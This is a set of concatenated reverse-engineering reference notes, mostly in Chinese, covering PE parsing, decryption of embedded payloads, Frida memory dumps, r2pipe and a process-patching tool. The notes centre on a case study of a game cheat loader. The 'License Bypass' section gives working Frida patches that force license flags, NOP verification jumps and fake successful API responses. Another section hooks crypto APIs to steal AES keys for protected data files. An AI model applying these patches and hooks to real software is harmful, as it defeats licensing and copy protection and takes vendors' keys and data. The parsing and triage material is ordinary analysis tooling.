magic = struct.unpack_from('<H', data, pe+0x18)[0]  # 0x20b = PE32+
opt_off = pe + 0x18 + (0xF0 if magic == 0x20b else 0xE0)

for i in range(n):
    s_off = opt_off + i * 40
    name = data[s_off:s_off+8].rstrip(b'\x00').decode('ascii','ignore')
    vsize = struct.unpack_from('<I', data, s_off+8)[0]
    rva = struct.unpack_from('<I', data, s_off+12)[0]
    rsize = struct.unpack_from('<I', data, s_off+16)[0]
    foff = struct.unpack_from('<I', data, s_off+20)[0]
    print(f"  {name}: RVA=0x{rva:08x} VSize=0x{vsize:08x} RSize=0x{rsize:08x} FOff=0x{foff:08x}")
```

RCDATA 自定义归档格式：

```python
# 格式: num_entries(4) + [name_len(2) + name(ASCII) + data_len(4) + data]
num = struct.unpack_from('<I', data, off)[0]
pos = off + 4
for i in range(num):
    name_len = struct.unpack_from('<H', data, pos)[0]
    pos += 2
    name = data[pos:pos+name_len].decode('ascii')
    pos += name_len
    data_len = struct.unpack_from('<I', data, pos)[0]
    pos += 4
    # data[pos:pos+data_len] = file content
    pos += data_len
```

### Phase 2: XOR 解密算法逆向

定位：r2 追踪 `FindResourceW` → `LoadResource` → 解密函数调用链。

```bash
r2 -q -c 'aaa; axt @ sym.imp.KERNEL32.dll_FindResourceW' target.exe
```

密钥定位：在 .rdata 段搜索高熵数据（紧邻字符串表的 16/24/32 字节块）。

常见 XOR 模式：

```python
# 固定密钥循环 XOR
decrypted = bytes(d ^ key[i % len(key)] for i, d in enumerate(encrypted))

# 带变换的循环 XOR（每字节前变换密钥状态）
key = bytearray(initial_key)
for i in range(len(encrypted)):
    for j in range(key_len):
        key[j] = transform(key[j])  # 通常是模乘+减法
    decrypted[i] = encrypted[i] ^ key[i % key_len]
```

AVX/标量双路径特征（同一变换的两种实现）：

```asm
; AVX 路径: vpmovzxbw + vpmullw + psubb
; 标量路径: imul ecx, eax, 0x53 / mov eax, 0x25 / sub al, cl
```

### Phase 3: 内存 Dump 转 PE

**问题**：打包型 DLL 的 .text/.data 节在磁盘上 RawSize=0，必须从运行时内存提取。

**Frida dump**：

```javascript
var base = null;
Process.enumerateModules().forEach(function(m) {
    if (m.path.indexOf("TARGET") !== -1) { base = m.base; }
});
var file = new File(dumpPath, "wb");
for (var off = 0; off < size; off += 4096) {
    file.write(base.add(off).readByteArray(4096));
}
file.close();
```

**PE 节表修正**（使 IDA/r2 可直接加载）：

```python
# 原始: RawSize=0, RawOffset=0（打包态）
# 修正: RawSize=VirtSize, RawOffset=RVA（内存布局 = 文件布局）
for i in range(n):
    s_off = opt_off + i * 40
    vsize = struct.unpack_from('<I', dump, s_off+8)[0]
    rva = struct.unpack_from('<I', dump, s_off+12)[0]
    struct.pack_into('<I', new_dump, s_off+16, vsize)  # RawSize = VirtSize
    struct.pack_into('<I', new_dump, s_off+20, rva)    # RawOffset = RVA
```

### Phase 4: 验证逻辑定位

**字符串引用追踪**（在 .text 段搜索 LEA [rip+disp32]）：

```python
for off in range(text_start, text_end):
    if data[off] in (0x48, 0x4C) and data[off+1] == 0x8D:
        b2 = data[off+2]
        if (b2 & 0xC7) == 0x05:  # RIP-relative addressing
            disp = struct.unpack_from('<i', data, off+3)[0]
            target = off + 7 + disp
            if target == string_rva:
                # Found code reference to string
```

**常见验证模式**：

```asm
call verify_func      ; 返回 al=0 失败, al=1 成功
test al, al           ; 检查返回值
je error_path         ; 条件跳转
```

### Phase 5: License Bypass

**方案优先级**（从安全到激进）：

1. **License 标志位 patch**（最安全，不影响程序逻辑）

```javascript
// 找到标志位地址（通过字符串引用追踪），设为有效值
var flag = base.add(flagOffset);
Memory.patchCode(flag, 1, function(p) { p.writeByteArray([0x01]); });
```

2. **路由 NOP**（跳过页面/功能验证）

```javascript
// NOP 掉条件跳转，强制走成功路径
Memory.patchCode(jeAddr, 2, function(p) { p.writeByteArray([0x90, 0x90]); });
```

3. **响应模板 patch**（API 层返回成功）

```javascript
// {"ok":false → {"ok":true （注意保持字节长度一致）
Memory.patchCode(addr.add(6), 5, function(p) {
    p.writeByteArray([0x74, 0x72, 0x75, 0x65, 0x20]); // "true "
});
```

**绝对不要做的事**：

- 不要 patch `je→jne`：成功路径需要有效数据，会导致死锁/crash
- 不要 patch `test al,al` 为 `mov al,1`：同上
- 不要直接 patch 验证函数的返回值：上下文未初始化会导致下游崩溃

**正确做法**：patch 标志位或 NOP 条件跳转，让程序自然走成功路径。

### Phase 6: AES 密钥捕获

当模型/数据文件用 AES 加密时，hook Windows CryptoAPI 或 OpenSSL：

```javascript
// BCrypt API
var genKey = findExport("bcrypt.dll", "BCryptGenerateSymmetricKey");
Interceptor.attach(genKey, {
    onEnter: function(args) { this.pbSecret = args[5]; this.cbSecret = args[6].toInt32(); },
    onLeave: function(retval) {
        if (retval.toInt32() >= 0 && this.pbSecret && this.cbSecret > 0) {
            var hex = Array.from(new Uint8Array(this.pbSecret.readByteArray(this.cbSecret)))
                .map(function(b){return ("0"+b.toString(16)).slice(-2)}).join("");
            console.log("[KEY] len=" + this.cbSecret + " hex=" + hex);
        }
    }
});

// OpenSSL (libcrypto)
var aesInit = findExport("libcrypto-1_1-x64.dll", "AES_set_encrypt_key");
if (aesInit) {
    Interceptor.attach(aesInit, {
        onEnter: function(args) {
            var keyLen = args[1].toInt32();
            var keyBytes = new Uint8Array(args[0].readByteArray(keyLen / 8));
            var hex = Array.from(keyBytes).map(function(b){return ("0"+b.toString(16)).slice(-2)}).join("");
            console.log("[AES KEY] bits=" + keyLen + " hex=" + hex);
        }
    });
}
```

**重要区分**：一个程序可能使用多组 AES 密钥用于不同目的：
- License 通信用密钥（频繁调用，128-bit）
- 配置加密用密钥
- 数据/模型解密用密钥（仅在加载时调用，可能 256-bit）

Hook `AES_set_encrypt_key` 会捕获所有密钥。需要根据调用时机和密钥长度区分用途。数据解密密钥通常只在触发加载操作时出现一次。

**进阶：hook `EVP_CipherInit_ex`**（捕获 key + IV + 算法）：
```javascript
var evpCipher = findExport("libcrypto-1_1-x64.dll", "EVP_CipherInit_ex");
Interceptor.attach(evpCipher, {
    onEnter: function(args) {
        if (!args[2].isNull()) {
            var key = new Uint8Array(args[2].readByteArray(32));
            console.log("[KEY] " + Array.from(key).map(b=>("0"+b.toString(16)).slice(-2)).join(""));
        }
        if (!args[3].isNull()) {
            var iv = new Uint8Array(args[3].readByteArray(16));
            console.log("[IV] " + Array.from(iv).map(b=>("0"+b.toString(16)).slice(-2)).join(""));
        }
    }
});
```

## Frida 17.x 兼容性

`Module.findExportByName()` 在 Windows 上报 TypeError，必须用 `enumerateExports()` 遍历：

```javascript
function findExport(dll, name) {
    try {
        var mod = Process.findModuleByName(dll);
        if (!mod) return null;
        var e = mod.enumerateExports();
        for (var i = 0; i < e.length; i++) if (e[i].name === name) return e[i].address;
    } catch(ex) {}
    return null;
}
```

## 踩坑速查

| 问题 | 原因 | 解决 |
|------|------|------|
| Frida `findExportByName` 报 TypeError | Frida 17.x API 变更 | 用 `enumerateExports()` 遍历 |
| Memory.scan 回调不触发 | 脚本退出后才执行 | 用 `setTimeout` 或写文件 |
| patch `je→jne` 导致死锁 | 成功路径需要有效数据 | 改 patch 标志位 |
| 运行时标志位为 0 | dump 是验证后的值 | 必须运行时 patch |
| 页面通但 API 返回 Forbidden | 两套独立检查 | 同时 patch 标志位 |
| r2 `aaa` 超时 | 大文件全量分析 | 用 `rafind2`/字符串搜索替代 |
| MSYS `/tmp/` Python 找不到 | 路径映射不同 | Python 用 `C:\` 路径 |
| Hook BCrypt 无输出 | DLL 用 OpenSSL 而非 BCrypt | 检查 `libcrypto` 导入，hook OpenSSL |
| 抓到 AES-128 密钥但数据解不开 | 抓到的密钥是 license 通信用的，不是数据解密密钥 | 数据文件可能用 AES-256 + 独立密钥。需 hook `EVP_CipherInit_ex` 的 key/iv 参数，在触发解密的操作时捕获 |
| 所有 socket hook 无反应但 curl 收到响应 | DLL 用直接系统调用 | 放弃 hook，用 `Memory.patchCode` 直接改数据段 |
| 多次 patch 后进程不响应 | 累积 patch 破坏内部状态 | 重启进程后一次性应用所有 patch |
| PyInstaller 应用无输出 | 需要 GUI 或 display | 用 `cmd.exe /c start` 启动 |

## 实战案例

完整案例见仓库 `ADWMC/gh-aimbot-analysis`：
- `docs/gh-loader-re-full.md` — 全流程记录
- `scripts/gh_full_bypass.js` — 一键绕过脚本
- `dump/gh_unpacked.dll` — 无加密版 PE（IDA 可直接加载）

<!-- from pe-memory-dump-reconstruction.md -->
# PE Memory Dump Reconstruction

## When to Use

You have a raw memory dump of a packed/encrypted PE (DLL or EXE) where:
- Section headers show RSize=0 (empty on disk)
- The binary is unpacked in memory but packed on disk
- IDA/r2 can't load the original file because sections have no raw data
- You need to do static analysis on the runtime-unpacked code

## Workflow

### Step 1: Dump from Runtime with Frida

```javascript
var base = null;
var size = 0;
Process.enumerateModules().forEach(function(m) {
    if (m.path.indexOf("TARGET") !== -1) {
        base = m.base; size = m.size;
    }
});

var file = new File("C:\\dump.bin", "wb");
for (var off = 0; off < size; off += 4096) {
    try {
        file.write(base.add(off).readByteArray(Math.min(4096, size - off)));
    } catch(e) {
        file.write(new ArrayBuffer(Math.min(4096, size - off)));
    }
}
file.close();
```

### Step 2: Fix Section Headers for Flat Mapping

The dump is in memory layout (RVA = file offset from base). Fix section headers
so RawOffset = RVA and RawSize = VirtSize:

```python
import struct

with open('dump.bin', 'rb') as f:
    dump = bytearray(f.read())

pe_off = struct.unpack_from('<I', dump, 0x3C)[0]
n = struct.unpack_from('<H', dump, pe_off+6)[0]
magic = struct.unpack_from('<H', dump, pe_off+0x18)[0]
opt_off = pe_off + 0x18 + (0xF0 if magic == 0x20b else 0xE0)

for i in range(n):
    s_off = opt_off + i * 40
    vsize = struct.unpack_from('<I', dump, s_off+8)[0]
    rva = struct.unpack_from('<I', dump, s_off+12)[0]
    struct.pack_into('<I', dump, s_off+16, vsize)  # RawSize = VirtSize
    struct.pack_into('<I', dump, s_off+20, rva)    # RawOffset = RVA

with open('unpacked.dll', 'wb') as f:
    f.write(dump)
```

### Step 3: Load in IDA/r2

The reconstructed PE can now be loaded directly:
- IDA: File -> Open -> select unpacked.dll, IDA auto-detects PE64
- r2: `r2 -B <base> unpacked.dll` (base from the original module load address)

## Key Insight

Packed PE files (VMP, Themida, custom packers) have sections with RawSize=0.
The actual code/data is encrypted in the file and decrypted at runtime.
The memory dump captures the post-decryption state.
Fixing headers makes the dump a valid PE that analysis tools can load directly.

## Pitfalls

| Problem | Fix |
|---------|-----|
| IDA shows wrong addresses | Use `-B base_addr` to set correct base |
| Some pages are zero-filled | Unreadable pages were filled with 0x00 during dump |
| r2 aaa hangs on large dump | Skip full analysis, use `rafind2` + targeted `pd` |
| Section permissions wrong | Headers preserved original permissions, which are correct |

<!-- from pe-payload-extraction.md -->
# PE 资源段加密 Payload 提取与解密

当 PE 文件 `.rsrc` 段异常大（>5MB），或 `FindResourceW`/`LoadResource` 出现在导入表中时，很可能包含嵌入式加密 payload（DLL/配置/证书）。

## 快速识别

```python
# Python: 检查 .rsrc 段大小和可疑导入
import struct
with open('target.exe', 'rb') as f:
    data = f.read()
pe = struct.unpack_from('<I', data, 0x3C)[0]
n = struct.unpack_from('<H', data, pe+6)[0]
magic = struct.unpack_from('<H', data, pe+0x18)[0]
is64 = magic == 0x20b
opt_off = pe + 0x18 + (0xF0 if is64 else 0xE0)

for i in range(n):
    name = data[opt_off+i*40:opt_off+i*40+8].rstrip(b'\x00').decode('ascii','ignore')
    rsize = struct.unpack_from('<I', data, opt_off+i*40+16)[0]
    if rsize > 5*1024*1024:
        print(f"Suspicious section: {name} ({rsize/1024/1024:.1f}MB)")
```

可疑导入关键词：`FindResourceW`, `LoadResource`, `LockResource`, `SizeofResource`, `CreateRemoteThread`, `WriteProcessMemory`, `VirtualAllocEx`

## 资源目录解析

### 结构

```
.rsrc section
├── RT_ICON (3)
├── RT_RCDATA (10)        ← 嵌入式数据通常在这里
│   ├── ID 100
│   │   └── Lang 1033 → Data Entry (RVA, Size)
│   └── ID 101
│       └── Lang 1033 → Data Entry (RVA, Size)
├── RT_GROUP_ICON (14)
└── RT_MANIFEST (24)
```

### 解析脚本

```python
import struct

def parse_rsrc(data, rsrc_section_rva, rsrc_section_foff):
    """解析 PE 资源目录，返回 [(name, file_offset, size), ...]"""
    BASE = rsrc_section_foff
    results = []
    
    def rsrc_to_foff(rva_offset):
        return BASE + rva_offset
    
    # 根目录
    root_off = BASE
    num_named = struct.unpack_from('<H', data, root_off + 12)[0]
    num_id = struct.unpack_from('<H', data, root_off + 14)[0]
    
    RT_TYPES = {1:'CURSOR',2:'BITMAP',3:'ICON',4:'MENU',5:'DIALOG',6:'STRING',
                7:'FONTDIR',8:'FONT',9:'ACCELERATOR',10:'RCDATA',11:'MESSAGETABLE',
                12:'GROUP_CURSOR',14:'GROUP_ICON',16:'VERSION',24:'MANIFEST'}
    
    def parse_dir(offset, level=0, prefix=""):
        off = offset + 16
        nn = struct.unpack_from('<H', data, offset + 12)[0]
        ni = struct.unpack_from('<H', data, offset + 14)[0]
        
        for i in range(nn + ni):
            name_val = struct.unpack_from('<I', data, off)[0]
            child_val = struct.unpack_from('<I', data, off + 4)[0]
            
            # 获取名称
            if name_val & 0x80000000:
                name_off = rsrc_to_foff(name_val & 0x7FFFFFFF)
                name_len = struct.unpack_from('<H', data, name_off)[0]
                name = data[name_off+2:name_off+2+name_len*2].decode('utf-16-le', errors='ignore')
            else:
                name = RT_TYPES.get(name_val, f"ID_{name_val}") if level == 0 else str(name_val)
            
            if child_val & 0x80000000:
                # 子目录
                parse_dir(rsrc_to_foff(child_val & 0x7FFFFFFF), level+1, prefix + f"{name}/")
            else:
                # 数据条目
                de_off = rsrc_to_foff(child_val)
                d_rva = struct.unpack_from('<I', data, de_off)[0]
                d_size = struct.unpack_from('<I', data, de_off + 4)[0]
                d_foff = rsrc_section_foff + (d_rva - rsrc_section_rva)
                results.append((f"{prefix}{name}", d_foff, d_size))
            
            off += 8
    
    parse_dir(root_off)
    return results

# 使用示例
# .rsrc: RVA=0x62000, FileOff=0x4ce00
entries = parse_rsrc(data, rsrc_section_rva=0x62000, rsrc_section_foff=0x4ce00)
for name, foff, size in entries:
    print(f"{name}: offset=0x{foff:x} size=0x{size:x}({size/1024/1024:.1f}MB)")
```

## 常见加密模式

### 模式 1: 简单 XOR（密钥在代码中）

```python
# 密钥通常作为 mov/movabs 指令的立即数嵌入代码
# r2 定位: 搜索 "LoadDllFromResource" 等字符串，追踪 xref 找到解密函数
# 从解密函数的 mov 指令提取密钥

key = bytes.fromhex('aabbccdd...')  # 从代码中提取
decrypted = bytes(data[i] ^ key[i % len(key)] for i in range(size))
```

### 模式 2: 有状态 XOR（密钥逐字节变换）

**案例: GH_Loader (网易云future.exe)**

```python
# 初始密钥通过 movups + movabs 从 .rdata 段加载
# 每次 XOR 前，全部密钥字节执行累积变换
key_init = bytes.fromhex('7ca818b81fa4db3de4d44565fa3400c8') + b'\xbc\x42\x66\xfc\x8a\xf1\xb3\x99'

def transform_byte(b):
    return (0x25 - (b * 0x53)) & 0xFF

def decrypt_stateful_xor(encrypted, key_init):
    key = bytearray(key_init)
    out = bytearray(len(encrypted))
    for i in range(len(encrypted)):
        for j in range(len(key)):
            key[j] = transform_byte(key[j])
        out[i] = encrypted[i] ^ key[i % len(key)]
    return bytes(out)
```

**识别特征：**
- 解密函数内有双层循环（外层遍历数据，内层遍历密钥字节）
- 密钥变换使用 `imul` + `sub` 模式（如 `imul ecx, eax, 0x53; mov eax, 0x25; sub al, cl`）
- AVX 路径使用 `vpmullw` + `psubb` 做向量化变换

**提取密钥方法：**
1. `rafind2` 搜索 "LoadDllFromResource" / "decrypted" 等字符串
2. `axt` 找到解密函数
3. 函数入口附近找 `movups xmm, [rip+disp]`（加载16字节）+ `movabs rax, imm64`（加载8字节）
4. `movups` 的 RIP-relative 地址指向 .rdata 中的16字节初始密钥
5. `movabs` 的立即数是密钥后8字节

### 模式 3: AES-256（密钥在共享内存/环境变量中）

```python
# 头部特征: 自定义头 + "256.aes" 文件名
# 02 00 00 00 07 00 "256.aes" <encrypted_data>
# 密钥通常通过 CreateFileMapping + MapViewOfFile 传递
# 或通过 SetEnvironmentVariableW 设置
# 需要动态分析或逆向密钥派生函数
```

### 模式 4: RC4

```python
# 特征: 256 字节 S-box 初始化 + KSA + PRGA
# 常见于轻量级保护
def rc4(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = bytearray()
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(byte ^ S[(S[i] + S[j]) % 256])
    return bytes(out)
```

## DLL 注入器分析流程

```
1. 快速识别
   file target.exe                    → PE32+ GUI, 大 .rsrc 段
   r2 -q -c 'ii' target.exe          → FindResourceW, CreateRemoteThread, WriteProcessMemory
   r2 -q -c 'iz' target.exe          → "cloudmusic.exe", "LdrInject", "GH_Loader"

2. 确定注入目标
   iz 搜索目标进程名                    → "cloudmusic.exe", "target_process.exe"
   iz 搜索 DLL 路径                    → "C:\ProgramData\XXX\payload.dll"

3. 定位加密 payload
   解析资源目录                         → 找 RCDATA 类型的大数据块
   检查前几个字节                       → MZ 头(未加密) / 高熵(加密) / 已知头格式

4. 提取密钥
   iz 搜索 "decrypt"/"LoadDll"         → 找到解密相关字符串
   axt 追踪到解密函数                   → 定位密钥加载指令
   pd 查看函数前几十条指令              → 提取 movups/movabs 立即数

5. 解密并分析 payload
   解密后 file 命令检查类型             → PE DLL / ELF / ZIP
   r2 -q -c 'ii' payload.dll          → 查看导入判断功能
   iz 搜索 payload 字符串              → 可能全部加密（强混淆）

6. 判断用途
   导入 D3D/DXGI                       → overlay 渲染
   导入 WS2_32/WinHTTP                 → 网络通信
   导入 CryptCreateHash                → 许可证验证
   导入 IPHLPAPI/HID                   → HWID 绑定
```

## Pitfalls

| 问题 | 原因 | 解决 |
|------|------|------|
| 解密后不是 PE/ELF | XOR 密钥错误或变换算法理解有误 | 用已知明文验证（如 MZ 头 `4d 5a`）反推密钥前2字节 |
| 资源目录解析 offset 越界 | RVA 到文件偏移转换错误 | 确认 .rsrc 段的 RVA 和 FileOff 正确对应 |
| 有状态 XOR 解密太慢 | 21MB 数据逐字节+逐密钥字节变换 | 用 C 扩展或 numpy 向量化；或只解密前 4KB 验证类型 |
| AVX 路径和标量路径结果不同 | 两条路径的变换公式可能有细微差异 | 优先信任标量路径（更易读），AVX 是优化版本 |
| RCDATA/101 有 "256.aes" 但无法解密 | AES 密钥不在文件中，需要动态获取 | 需要运行时 hook 或逆向密钥派生函数 |
| 资源段中的数据不是 RCDATA | 某些打包器用 RT_STRING 或自定义类型 | 遍历所有资源类型，检查每个数据块的前几个字节 |

<!-- from process-patch-reference.md -->
# process_patch.py 完整参数参考

> 通用进程 Patch + 值捕获工具。替代手写 ctypes 脚本（OpenProcess/VirtualProtectEx/WriteProcessMemory 等样板代码）。
> 平台支持: 仅 Windows。

## 调用方式

```bash
"python" "scripts/process_patch.py" \
  --exe TARGET.EXE \
  --patch 0x40234C:EB \
  --write-data 0x422600:4B435446 \
  --write-code 0x40234E:56578D... \
  --capture 0x422480:16 \
  --signal 0x42248C:DEADBEEF \
  --trigger click:1002 \
  --timeout 15 \
  --output "task-dir/patch_result.json"
```

## 参数详解

### 基础参数

| 参数 | 必填 | 说明 |
|------|------|------|
| `--exe PATH` | 是 | 目标可执行文件路径 |
| `--output PATH` | 是 | 输出 JSON 路径 |
| `--window-title STR` | 否 | 查找窗口的标题子串（默认用 exe 文件名去除扩展名） |

### 写入参数（格式: `ADDR:HEXBYTES`，可多次使用）

| 参数 | 说明 |
|------|------|
| `--patch ADDR:HEXBYTES` | 通用字节覆盖 |
| `--write-data ADDR:HEXBYTES` | 写入数据段（不刷新指令缓存） |
| `--write-code ADDR:HEXBYTES` | 写入代码段（自动 FlushInstructionCache，用于 code cave） |

### 捕获与同步参数

| 参数 | 格式 | 说明 |
|------|------|------|
| `--capture` | `ADDR:SIZE`（可多次） | 捕获指定地址和大小的内存数据 |
| `--signal` | `ADDR:VALUE`（单次） | 轮询等待 4 字节 DWORD 值出现（十六进制），用于同步 |
| `--trigger` | `ACTION:PARAM`（单次） | 触发动作，目前支持 `click:CTRL_ID`（通过 BM_CLICK 点击按钮） |

### 控制参数

| 参数 | 默认值 | 说明 |
|------|--------|------|
| `--timeout SEC` | 15 | 信号等待超时（秒） |
| `--settle SEC` | 2.0 | 无 `--signal` 时的等待时间（秒） |
| `--no-kill` | false | 完成后不终止进程（用于后续截图或 Frida attach） |

## 执行流程

```
启动进程 → 查找窗口(2s+8s超时) → OpenProcess → 写入数据 → 写入代码 → 应用补丁
→ 触发动作 → 等待信号/等待稳定 → 捕获数据 → 清理
```

**写入顺序**: data → code → patch。code cave 场景需先写数据再写代码。

## 输出 JSON 格式

```json
{
  "success": true,
  "pid": 12345,
  "hwnd": "0x00123456",
  "patches_applied": ["0x40234C:eb", "0x40234E:56578d..."],
  "captures": {
    "0x422480": {"hex": "4b435446...", "size": 16}
  },
  "signal_received": true,
  "error": null
}
```

### success 判定逻辑

- 未指定 `--signal`: 操作完成即 `success=true`
- 指定了 `--signal`: **必须收到信号**才算 `success=true`；进程崩溃或超时均返回 `success=false`

### `--no-kill` 后续操作

使用 `--no-kill` 后，进程保持存活。输出 JSON 包含 `pid` 和 `hwnd`，可用于：
- Frida attach: `frida -p <pid>`
- 后续内存操作: 需自行编写 ctypes 脚本（process_patch.py 只能启动新进程，无法操作已有进程）

## 常见场景

### 场景 1: Patch 跳转 + 捕获计算结果

```bash
"python" "scripts/process_patch.py" \
  --exe crackme.exe \
  --patch 0x401234:EB \
  --capture 0x422480:16 \
  --trigger click:1002 \
  --settle 3 \
  --output "task-dir/patch_result.json"
```

### 场景 2: Code cave 注入 + 信号同步

```bash
"python" "scripts/process_patch.py" \
  --exe crackme.exe \
  --write-data 0x422600:4B435446 \
  --write-code 0x40234E:56578D6C... \
  --patch 0x401000:E949230000 \
  --signal 0x42248C:DEADBEEF \
  --trigger click:1002 \
  --timeout 15 \
  --output "task-dir/patch_result.json"
```

### 场景 3: 只读内存（不 patch）

```bash
"python" "scripts/process_patch.py" \
  --exe target.exe \
  --capture 0x403000:256 \
  --no-kill \
  --settle 5 \
  --output "task-dir/mem_read.json"
```

<!-- from protection-detection-methodology.md -->
# PE/ELF 保护迹象：候选识别入口

> 本页是分诊入口，不是按产品名自动选工具的指令。先保存样本哈希、格式/架构、入口映射及目标问题；需要恢复代码时再读 `packer-handling.md`。不运行未经隔离的未知程序。

## 观察、解释、排除

| 可观察线索 | 候选解释 | 必须排除或验证 |
|---|---|---|
| `UPX!`、`.upx`、`.vmp`、Themida 等字符串/段名 | 对应家族或伪造签名 | PE/ELF 合法头、真实段/程序头映射、入口及写入/解码路径；单一匹配不确认产品或算法 |
| 文件或局部高熵、少量导入 | 压缩/加密代码或资源、媒体文件、编译器布局 | 目标函数是否仍可定位；与入口/装载期数据流是否相关。阈值不是壳的证明 |
| 入口 stub 对非文件代码区写入，之后转入目标区域 | 装载期变换或 JIT | 源/目标范围、页权限及控制转移，追踪器的覆盖是否有效 |
| 调度器与高频间接跳转、字节码表 | 局部虚拟化或普通解释器 | 业务函数的输入输出边界、字节码使用者；不是整程序加壳的证明 |
| 磁盘有函数但运行时字节不同 | 重定位、运行时补丁、自修改、监测器偏差 | 地址基址、页版本、输入和时间点；不同采集器交叉核验 |

用外部保护器识别工具（如 Detect It Easy / exepipe，宿主 shell 执行，原始输出 `save_evidence` 入链）取得签名和熵**候选**。工具输出不证明具体壳名、压缩算法、密钥、真实 OEP 或脱壳成功；没有签名也不能排除保护。不要根据 `.vmp` 直接“必须 Frida”、根据 `UPX_BySpra` 直接“静态不可能”，也不要在原文件上直接运行解包命令。把候选标为 `suspected`；独立布局/写入/转移证据才能标 `structural`；实际变换的原始记录或可验证离线复算才能标 `observed`。

## 决策出口

- 目标代码可见：沿输入/输出做静态切片；行为声明用原程序正负对照验证。
- 目标不可见但存在装载变换证据：读 `packer-handling.md`，记录静态障碍与两个不同的动态预测，检查运行隔离与观测器；不足则走静态变换切片。
- 只有签名：优先查本构建映射和目标链，不触发解包/动态。
- 运行失败或跟踪丢事件：标记未定，记录工具和环境故障，不将未观察到的行为当不存在。

可核实结果必须附样本身份、文件偏移/RVA 映射及 E-id。通用规则不包含某一壳的固定偏移或密钥。

<!-- from r2pipe-reference.md -->
# r2pipe 速查手册

> radare2 Python API，通过 r2pipe 连接 r2 实例进行自动化分析

## 安装与连接

```python
import r2pipe

# 打开文件
r2 = r2pipe.open("target.bin")

# 打开并自动分析
r2 = r2pipe.open("target.bin", flags=["-2"])  # -2 = quiet mode
r2.cmd("aaa")  # 全量分析

# 连接远程 r2
r2 = r2pipe.open("http://localhost:9090")

# 连接后清理
r2.quit()
```

## 基础分析

```python
# 获取文件信息
info = r2.cmdj("ij")
print(info["core"]["file"], info["bin"]["arch"], info["bin"]["bits"])

# 全量分析
r2.cmd("aaa")

# 分析函数
r2.cmd("af @ main")  # 分析 main 函数
r2.cmd("af @@ sym.*")  # 分析所有符号函数
```

## 函数操作

```python
# 列出所有函数
funcs = r2.cmdj("aflj")
for f in funcs:
    print(f"0x{f['offset']:x}  {f['name']}  size={f['size']}")

# 获取当前函数信息
func = r2.cmdj("afij")
# 获取函数边界
bounds = r2.cmd("afi")

# 搜索函数
r2.cmd("aflj | grep keyword")
```

## 反汇编

```python
# 反汇编 20 条指令
disasm = r2.cmd("pd 20 @ main")

# 反汇编并获取 JSON
disasm_json = r2.cmdj("pdj 20 @ main")

# 获取当前地址的指令
insn = r2.cmdj("aoj")[0]
print(insn["opcode"], insn["type"])

# 反编译 (需要 r2ghidra)
decomp = r2.cmd("pdg @ main")  # Ghidra decompiler
```

## 字符串操作

```python
# 获取所有字符串
strings = r2.cmdj("izj")
for s in strings:
    print(f"0x{s['vaddr']:x}  {s['string']}")

# 搜索字符串
r2.cmd("/ password")

# 字符串 XREF
r2.cmd("axt @ str.password")
```

## 内存读写

```python
# 读取字节
byte_val = r2.cmdj("pv1 @ addr")  # 1 byte
word_val = r2.cmdj("pv4 @ addr")  # 4 bytes
qword_val = r2.cmdj("pv8 @ addr")  # 8 bytes

# 读取 hex
hex_data = r2.cmd("p8 16 @ addr")

# 写入字节 (Patch)
r2.cmd("wx 90909090 @ addr")  # NOP x4
r2.cmd("wa nop @ addr")  # 单条 NOP
r2.cmd("wa b 0x1234 @ addr")  # 写入跳转

# 批量 NOP
r2.cmd(f"wx {'90' * length} @ {addr}")
```

## 段/节信息

```python
# 获取所有段
sections = r2.cmdj("iSj")
for s in sections:
    print(f"{s['name']:10s}  0x{s['vaddr']:x}  {s['vsize']} bytes")

# 获取所有段
segments = r2.cmdj("iSj")
```

## 导入/导出

```python
# 导入表
imports = r2.cmdj("iij")
for imp in imports:
    print(f"{imp['name']} @ 0x{imp['plt']:x}")

# 导出表
exports = r2.cmdj("iEj")
for exp in exports:
    print(f"{exp['name']} @ 0x{exp['vaddr']:x}")
```

## XREF 追踪

```python
# 获取引用到 addr 的所有位置
xrefs = r2.cmdj(f"axtj @ {addr}")
for ref in xrefs:
    print(f"  <- 0x{ref['from']:x} ({ref.get('fcn_name', 'unknown')})")

# 获取从 addr 出发的引用
xrefs = r2.cmdj(f"axfj @ {addr}")
```

## 控制流图

```python
# 获取函数 CFG (JSON)
cfg = r2.cmdj("agfj @ main")

# 导出 DOT
dot = r2.cmd("agfd @ main")

# 导出 SVG
svg = r2.cmd("agfs @ main")
```

## 搜索

```python
# 字节搜索
hits = r2.cmdj("/xj 90909090")
for hit in hits:
    print(f"NOP sled at 0x{hit['offset']:x}")

# 字符串搜索
hits = r2.cmdj("/sj password")

# ROP gadget
rops = r2.cmdj("/Rj pop; ret")
```

## 调试

```python
# 设置断点
r2.cmd("db main")
r2.cmd("db 0x1234")

# 运行
r2.cmd("dc")  # continue
r2.cmd("ds")  # step
r2.cmd("dso 10")  # step over 10 instructions

# 寄存器
regs = r2.cmdj("drj")
print(regs["rax"], regs["rsp"])

# 栈
stack = r2.cmd("pxr 64 @ rsp")
```

## 批量分析模板

```python
import r2pipe
import os
import json

def analyze_binary(target):
    r2 = r2pipe.open(target, flags=["-2"])
    r2.cmd("aaa")

    result = {
        "file": target,
        "arch": r2.cmdj("ij")["bin"]["arch"],
        "functions": len(r2.cmdj("aflj") or []),
        "strings": len(r2.cmdj("izj") or []),
        "imports": len(r2.cmdj("iij") or []),
        "exports": len(r2.cmdj("iEj") or []),
    }

    # Extract key functions
    for func in (r2.cmdj("aflj") or [])[:10]:
        decomp = r2.cmd(f"pdg @ {func['offset']}")
        if decomp:
            result[f"func_{func['name']}"] = decomp[:500]

    r2.quit()
    return result

# Batch process
for f in os.listdir("samples/"):
    if f.endswith((".bin", ".elf", ".exe")):
        r = analyze_binary(os.path.join("samples/", f))
        print(json.dumps(r, indent=2))
```

## YARA 集成 (需要 r2yara)

```python
# 加载 YARA 规则
r2.cmd("yr rules.yar")

# 扫描
matches = r2.cmdj("yrsj")
for m in matches:
    print(f"Rule: {m['rule']}")
```

<!-- from radare2-plugin-recommendations.md -->
# radare2 插件推荐清单

> 更新时间: 2026-07-17 | 环境: Windows 10 + Git Bash (MSYS2)

## 已安装

| 插件 | 版本 | 路径 | 用途 | 状态 |
|------|------|------|------|------|
| **r2ghidra** | 6.1.8 | scoop/apps/radare2/current/lib/plugins/core_r2ghidra.dll | Ghidra 反编译（`pdg` 命令） | ✅ 已安装 |
